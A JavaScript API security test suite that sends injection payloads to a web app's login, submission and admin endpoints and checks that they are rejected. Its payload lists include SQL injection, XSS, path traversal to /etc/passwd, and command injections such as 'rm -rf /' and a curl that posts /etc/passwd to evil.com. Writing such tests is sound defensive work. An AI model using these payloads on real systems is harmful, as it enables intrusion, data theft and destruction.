/**
 * 🧪 INPUT SANITIZATION VALIDATION TESTS
 * 
 * Comprehensive testing for input validation and sanitization vulnerabilities.
 * Tests SQL injection, XSS, command injection, path traversal, and LDAP injection prevention.
 */

const request = require('supertest');
const app = require('../../../src/app');
const errorInjection = require('../../utils/errorInjection');
const { setupTestDB, cleanupTestDB } = require('../../helpers/db');

describe('🧪 SECURITY: Input Sanitization Validation', () => {
  let validToken, adminToken;
  let maliciousPayloads;

  beforeAll(async () => {
    await setupTestDB();
    
    validToken = await errorInjection.getTestToken('qa');
    adminToken = await errorInjection.getTestToken('admin');
    maliciousPayloads = errorInjection.getMaliciousPayloads();
  });

  afterAll(async () => {
    await cleanupTestDB();
  });

  describe('💉 SQL Injection Prevention', () => {
    const sqlInjectionPayloads = [
      "'; DROP TABLE users; --",
      "' OR '1'='1",
      "' UNION SELECT * FROM users --",
      "admin'/*",
      "' OR 1=1#",
      "'; EXEC xp_cmdshell('dir'); --",
      "' AND (SELECT COUNT(*) FROM users) > 0 --",
      "1' OR '1'='1' /*",
      "'; INSERT INTO users (name) VALUES ('hacked'); --",
      "' OR SLEEP(5) --"
    ];

    test('Should sanitize SQL injection in authentication', async () => {
      for (const payload of sqlInjectionPayloads) {
        const response = await request(app)
          .post('/api/auth/login')
          .send({
            email: payload,
            password: payload
          });

        // Should not return 500 (SQL error) or 200 (successful injection)
        expect([400, 401]).toContain(response.status);
        expect(response.body.success).toBe(false);
        
        // Should not echo back SQL injection payload
        const responseText = JSON.stringify(response.body);
        expect(responseText).not.toContain('DROP TABLE');
        expect(responseText).not.toContain('UNION SELECT');
        expect(responseText).not.toContain('EXEC xp_cmdshell');
      }
    });

    test('Should sanitize SQL injection in search parameters', async () => {
      for (const payload of sqlInjectionPayloads) {
        const response = await request(app)
          .get('/api/sop-submissions')
          .query({
            search: payload,
            status: payload,
            template: payload
          })
          .set('Authorization', `Bearer ${validToken}`);

        // Should handle gracefully without SQL errors
        expect(response.status).not.toBe(500);
        
        if (response.status === 200) {
          expect(response.body.success).toBe(true);
          // Should not return unexpected data due to injection
          expect(Array.isArray(response.body.data)).toBe(true);
        }
      }
    });

    test('Should sanitize SQL injection in form data', async () => {
      for (const payload of sqlInjectionPayloads.slice(0, 3)) { // Test subset for performance
        const response = await request(app)
          .post('/api/sop-submissions')
          .set('Authorization', `Bearer ${validToken}`)
          .send({
            template: '507f1f77bcf86cd799439011',
            formData: {
              submitterName: payload,
              location: payload,
              entries: [
                { field: 'temperature', value: payload },
                { field: 'notes', value: payload }
              ]
            }
          });

        // Should validate input without SQL injection
        expect(response.status).not.toBe(500);
        
        if (response.status >= 400) {
          expect(response.body.success).toBe(false);
          // Should not expose SQL error details
          const responseText = JSON.stringify(response.body);
          expect(responseText).not.toMatch(/sql|mysql|mongodb|syntax error/i);
        }
      }
    });

    test('Should sanitize SQL injection in user management', async () => {
      for (const payload of sqlInjectionPayloads.slice(0, 2)) {
        const response = await request(app)
          .post('/api/admin/users')
          .set('Authorization', `Bearer ${adminToken}`)
          .send({
            name: payload,
            email: `test${Date.now()}@example.com`,
            password: 'ValidPass123!',
            legacyRole: 'qa'
          });

        expect(response.status).not.toBe(500);
        
        if (response.status >= 400) {
          expect(response.body.success).toBe(false);
        }
      }
    });
  });

  describe('🕷️ XSS (Cross-Site Scripting) Prevention', () => {
    const xssPayloads = [
      "<script>alert('xss')</script>",
      "javascript:alert('xss')",
      "<img src=x onerror=alert('xss')>",
      "<svg onload=alert('xss')>",
      "';alert('xss');//",
      "<iframe src=javascript:alert('xss')></iframe>",
      "<body onload=alert('xss')>",
      "<input onfocus=alert('xss') autofocus>",
      "<select onfocus=alert('xss') autofocus>",
      "<textarea onfocus=alert('xss') autofocus>"
    ];

    test('Should sanitize XSS in user registration', async () => {
      for (const payload of xssPayloads) {
        const response = await request(app)
          .post('/api/auth/register')
          .send({
            name: payload,
            email: `test${Date.now()}@example.com`,
            password: 'ValidPass123!',
            legacyRole: 'qa'
          });

        expect(response.status).not.toBe(500);
        
        // Should not echo back script tags
        const responseText = JSON.stringify(response.body);
        expect(responseText).not.toContain('<script>');
        expect(responseText).not.toContain('javascript:');
        expect(responseText).not.toContain('onerror=');
        expect(responseText).not.toContain('onload=');
      }
    });

    test('Should sanitize XSS in form submissions', async () => {
      for (const payload of xssPayloads.slice(0, 3)) {
        const response = await request(app)
          .post('/api/sop-submissions')
          .set('Authorization', `Bearer ${validToken}`)
          .send({
            template: '507f1f77bcf86cd799439011',
            formData: {
              submitterName: payload,
              notes: payload,
              entries: [{ field: 'comment', value: payload }]
            }
          });

        expect(response.status).not.toBe(500);
        
        // Verify XSS payload is sanitized
        const responseText = JSON.stringify(response.body);
        expect(responseText).not.toContain('<script>');
        expect(responseText).not.toContain('javascript:');
        expect(responseText).not.toContain('alert(');
      }
    });

    test('Should sanitize XSS in search and filter parameters', async () => {
      for (const payload of xssPayloads.slice(0, 2)) {
        const response = await request(app)
          .get('/api/sop-submissions')
          .query({
            search: payload,
            filter: payload
          })
          .set('Authorization', `Bearer ${validToken}`);

        expect(response.status).not.toBe(500);
        
        // Should not reflect XSS payload in response
        const responseText = JSON.stringify(response.body);
        expect(responseText).not.toContain('<script>');
        expect(responseText).not.toContain('javascript:');
      }
    });
  });

  describe('🗂️ Path Traversal Prevention', () => {
    const pathTraversalPayloads = [
      "../../../etc/passwd",
      "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
      "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
      "....//....//....//etc/passwd",
      "..%252f..%252f..%252fetc%252fpasswd",
      "/etc/passwd",
      "\\windows\\system32\\config\\sam",
      "file:///etc/passwd",
      "..%2f..%2f..%2fetc%2fpasswd"
    ];

    test('Should prevent path traversal in file operations', async () => {
      for (const payload of pathTraversalPayloads) {
        // Test file download endpoints if they exist
        const response = await request(app)
          .get(`/api/files/${encodeURIComponent(payload)}`)
          .set('Authorization', `Bearer ${validToken}`);

        // Should not expose system files
        expect([400, 403, 404]).toContain(response.status);
        
        if (response.body.message) {
          expect(response.body.message).not.toMatch(/root:|admin:|password/);
        }
      }
    });

    test('Should prevent path traversal in template references', async () => {
      for (const payload of pathTraversalPayloads.slice(0, 3)) {
        const response = await request(app)
          .post('/api/sop-submissions')
          .set('Authorization', `Bearer ${validToken}`)
          .send({
            template: payload,
            formData: { test: 'data' }
          });

        expect([400, 404]).toContain(response.status);
        expect(response.body.success).toBe(false);
      }
    });
  });

  describe('⚡ Command Injection Prevention', () => {
    const commandInjectionPayloads = [
      "; ls -la",
      "| cat /etc/passwd",
      "&& whoami",
      "`id`",
      "$(whoami)",
      "; ping -c 4 127.0.0.1",
      "| nc -l 4444",
      "&& curl http://malicious.com",
      "; rm -rf /",
      "$(curl -X POST http://evil.com/steal -d @/etc/passwd)"
    ];

    test('Should prevent command injection in form data', async () => {
      for (const payload of commandInjectionPayloads.slice(0, 3)) {
        const response = await request(app)
          .post('/api/sop-submissions')
          .set('Authorization', `Bearer ${validToken}`)
          .send({
            template: '507f1f77bcf86cd799439011',
            formData: {
              submitterName: payload,
              command: payload,
              entries: [{ field: 'system', value: payload }]
            }
          });

        expect(response.status).not.toBe(500);
        
        // Should not execute commands or expose system information
        const responseText = JSON.stringify(response.body);
        expect(responseText).not.toMatch(/uid=|gid=|root|admin|system/);
      }
    });

    test('Should prevent command injection in search parameters', async () => {
      for (const payload of commandInjectionPayloads.slice(0, 2)) {
        const response = await request(app)
          .get('/api/sop-submissions')
          .query({ search: payload })
          .set('Authorization', `Bearer ${validToken}`);

        expect(response.status).not.toBe(500);
        
        // Should not expose command execution results
        if (response.status === 200) {
          expect(response.body.success).toBe(true);
        }
      }
    });
  });

  describe('🔍 LDAP Injection Prevention', () => {
    const ldapInjectionPayloads = [
      "*)(uid=*",
      "*)(|(uid=*))",
      "admin)(&(password=*))",
      "*))%00",
      ")(cn=*",
      "*)(objectClass=*",
      "admin)(|(password=*))",
      "*)(userPassword=*"
    ];

    test('Should prevent LDAP injection in authentication', async () => {
      for (const payload of ldapInjectionPayloads) {
        const response = await request(app)
          .post('/api/auth/login')
          .send({
            email: payload,
            password: payload
          });

        expect([400, 401]).toContain(response.status);
        expect(response.body.success).toBe(false);
        
        // Should not expose LDAP structure
        const responseText = JSON.stringify(response.body);
        expect(responseText).not.toMatch(/objectClass|uid=|cn=|dn=/);
      }
    });

    test('Should prevent LDAP injection in user search', async () => {
      for (const payload of ldapInjectionPayloads.slice(0, 3)) {
        const response = await request(app)
          .get('/api/admin/users')
          .query({ search: payload })
          .set('Authorization', `Bearer ${adminToken}`);

        expect(response.status).not.toBe(500);
        
        if (response.status === 200) {
          expect(response.body.success).toBe(true);
          // Should not return unexpected user data
          expect(Array.isArray(response.body.data)).toBe(true);
        }
      }
    });
  });

  describe('📏 Input Length & Size Validation', () => {
    test('Should handle oversized string inputs', async () => {
      const oversizedString = 'A'.repeat(1000000); // 1MB string
      
      const response = await request(app)
        .post('/api/sop-submissions')
        .set('Authorization', `Bearer ${validToken}`)
        .send({
          template: '507f1f77bcf86cd799439011',
          formData: {
            submitterName: oversizedString,
            notes: oversizedString
          }
        });

      expect([400, 413]).toContain(response.status);
      expect(response.body.success).toBe(false);
    });

    test('Should handle oversized array inputs', async () => {
      const oversizedArray = new Array(100000).fill({ field: 'test', value: 'data' });
      
      const response = await request(app)
        .post('/api/sop-submissions')
        .set('Authorization', `Bearer ${validToken}`)
        .send({
          template: '507f1f77bcf86cd799439011',
          formData: {
            entries: oversizedArray
          }
        });

      expect([400, 413]).toContain(response.status);
      expect(response.body.success).toBe(false);
    });

    test('Should handle deeply nested objects', async () => {
      const deepObject = { a: { b: { c: { d: { e: { f: { g: 'deep' } } } } } } };
      
      const response = await request(app)
        .post('/api/sop-submissions')
        .set('Authorization', `Bearer ${validToken}`)
        .send({
          template: '507f1f77bcf86cd799439011',
          formData: deepObject
        });

      expect([400, 413]).toContain(response.status);
      expect(response.body.success).toBe(false);
    });
  });

  describe('🔤 Character Encoding & Unicode Attacks', () => {
    const unicodeAttacks = [
      '𝕏𝕐𝕑𝕒𝕓𝕔𝕕𝕖𝕗𝕘𝕙', // Mathematical script
      'test\x00null', // Null byte injection
      'test\r\ninjected', // CRLF injection
      '\\u003cscript\\u003e', // Unicode encoded script
      '%3Cscript%3E', // URL encoded script
      '\uFEFF<script>', // BOM + script
      'test\u202e\u202d', // Right-to-left override
      '\u0000\u0001\u0002\u0003' // Control characters
    ];

    test('Should handle unicode attacks in form data', async () => {
      for (const payload of unicodeAttacks) {
        const response = await request(app)
          .post('/api/sop-submissions')
          .set('Authorization', `Bearer ${validToken}`)
          .send({
            template: '507f1f77bcf86cd799439011',
            formData: {
              submitterName: payload,
              notes: payload
            }
          });

        expect(response.status).not.toBe(500);
        
        // Should not reflect dangerous unicode
        const responseText = JSON.stringify(response.body);
        expect(responseText).not.toContain('\\u003c');
        expect(responseText).not.toContain('\x00');
      }
    });
  });

  describe('🎯 Content-Type & MIME Validation', () => {
    test('Should validate Content-Type headers', async () => {
      const maliciousContentTypes = [
        'application/x-www-form-urlencoded; charset=utf-7',
        'text/html',
        'application/xml',
        'multipart/form-data',
        'application/json; charset=utf-7'
      ];

      for (const contentType of maliciousContentTypes) {
        const response = await request(app)
          .post('/api/sop-submissions')
          .set('Authorization', `Bearer ${validToken}`)
          .set('Content-Type', contentType)
          .send('{"template":"507f1f77bcf86cd799439011","formData":{"test":"data"}}');

        // Should handle gracefully
        expect(response.status).not.toBe(500);
      }
    });

    test('Should reject malformed JSON', async () => {
      const malformedJson = [
        '{"invalid": json}',
        '{"unclosed": "object"',
        '{invalid-json}',
        'not-json-at-all',
        '{"circular": {"ref": {"back": "circular"}}}'
      ];

      for (const json of malformedJson) {
        const response = await request(app)
          .post('/api/sop-submissions')
          .set('Authorization', `Bearer ${validToken}`)
          .set('Content-Type', 'application/json')
          .send(json);

        expect([400, 422]).toContain(response.status);
        expect(response.body.success).toBe(false);
      }
    });
  });
});
